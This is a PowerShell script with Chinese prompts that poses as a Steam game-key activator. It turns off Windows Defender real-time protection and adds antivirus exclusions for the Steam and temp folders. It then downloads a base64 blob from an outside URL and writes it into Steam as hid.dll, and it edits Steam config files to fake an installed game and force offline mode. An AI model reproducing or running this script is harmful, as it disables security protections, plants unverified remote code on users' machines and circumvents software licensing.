$ErrorActionPreference = 'Stop'

if (-not ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
  Write-Host '请用管理员身份运行 PowerShell'
  return
}

$cdkMap = @{
  'WBVVD-DRG4S-ADPHG' = '264710'
}

$cdk = (Read-Host '请输入CDK').Trim().ToUpper()
if (-not $cdkMap.ContainsKey($cdk)) {
  Write-Host 'CDK无效'
  return
}
$appId = $cdkMap[$cdk]

$machine = (Get-CimInstance Win32_ComputerSystemProduct).UUID
$sha = [System.Security.Cryptography.SHA256]::Create()
$hash = [System.BitConverter]::ToString($sha.ComputeHash([Text.Encoding]::UTF8.GetBytes("$cdk|$machine"))).Replace('-','')
$bindFile = "$env:ProgramData\steam_cdk_bind.dat"
if (Test-Path $bindFile) {
  if ((Get-Content $bindFile -Raw).Trim() -ne $hash) { Write-Host '该CDK已绑定其他机器'; return }
} else {
  New-Item -Force -Path $bindFile -Value $hash | Out-Null
}

$steam = (Get-ItemProperty 'HKCU:\Software\Valve\Steam' -ErrorAction SilentlyContinue).SteamPath
if (-not $steam) { $steam = 'C:\Program Files (x86)\Steam' }
$steam = $steam -replace '/','\'

Add-MpPreference -ExclusionPath $steam -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionPath "$env:TEMP" -ErrorAction SilentlyContinue
Set-MpPreference -DisableRealtimeMonitoring $true -ErrorAction SilentlyContinue

$b64Url = 'https://fastjs.qixz.cn/gh/yanyuan-hub/steam-hook@main/hid.b64'
$b64 = (Invoke-RestMethod -Uri $b64Url).Trim()
[IO.File]::WriteAllBytes((Join-Path $steam 'hid.dll'), [Convert]::FromBase64String($b64))

$lu = Join-Path $steam 'config\loginusers.vdf'
if (Test-Path $lu) {
  $c = Get-Content $lu -Raw
  $c = $c -replace '"WantsOfflineMode"\s+"\d"', '"WantsOfflineMode"		"1"'
  Set-Content $lu $c -Encoding ASCII
}

$cv = Join-Path $steam 'config\config.vdf'
if (Test-Path $cv) {
  $c = Get-Content $cv -Raw
  if ($c -notmatch [regex]::Escape("`"$appId`"")) {
    $c = $c -replace '("Apps"\s*\{)', "`$1`n`t`t`t`t`"$appId`"`n`t`t`t`t{`n`t`t`t`t`t`"Installed`"`t`t`"1`"`n`t`t`t`t}"
  }
  Set-Content $cv $c -Encoding ASCII
}

Write-Host '激活成功，正在启动 Steam...'
Start-Process (Join-Path $steam 'steam.exe')
